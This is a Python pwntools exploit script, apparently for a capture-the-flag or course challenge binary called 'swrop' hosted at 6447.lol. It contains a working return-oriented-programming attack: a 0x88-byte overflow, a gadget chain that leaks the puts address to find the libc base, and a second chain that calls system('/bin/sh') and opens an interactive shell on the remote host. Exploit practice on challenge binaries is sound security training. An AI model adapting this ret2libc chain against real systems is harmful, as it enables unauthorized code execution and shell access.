from pwn import *

host = "6447.lol"
port = "7004"
local = "./swrop"

p = remote(host, port)
# p = process(local)

libc_file = "/lib/x86_64-linux-gnu/libc.so.6"
remote_libc = "libc6_2.39-0ubuntu8.6_amd64.so"
elf= ELF(local)
libc = ELF(remote_libc)
rop = ROP(remote_libc)

def rop_exploit(address):
	payload = b'a' * 0x88
	payload += p64(0x4011da)  # pop rdi; nop; pop rbp; ret
	payload += p64(address)  # address to print
	# payload += p64(address)  # address to print
	payload += p64(0x0)       # dummy rbp value

	payload += p64(0x4011bc)  # call 0x1060; mov eax, 0; 
														# call 0x1176; mov eax, 1; pop rbp; ret;
	payload += p64(address)  # address to print
	# payload += p64(0x0)      # dummy rbp value

	return payload

p.sendlineafter(b'haq?\n', rop_exploit(0x404000))
addr_leak = int(p.recvline().strip()[::-1].hex(), 16)
libc.address = addr_leak - libc.symbols['puts']
print(hex(libc.symbols['puts']))
print(hex(addr_leak))
print(hex(libc.address))

payload = b'A' * 0x88
pop_rdi = libc.address + rop.find_gadget(["pop rdi", "ret"]).address
payload += p64(pop_rdi)
payload += p64(next(libc.search(b"/bin/sh")))
# payload += p64(libc.address + rop.find_gadget(["ret"]).address)
payload += p64(libc.symbols["system"])
p.sendline(payload)

p.interactive()

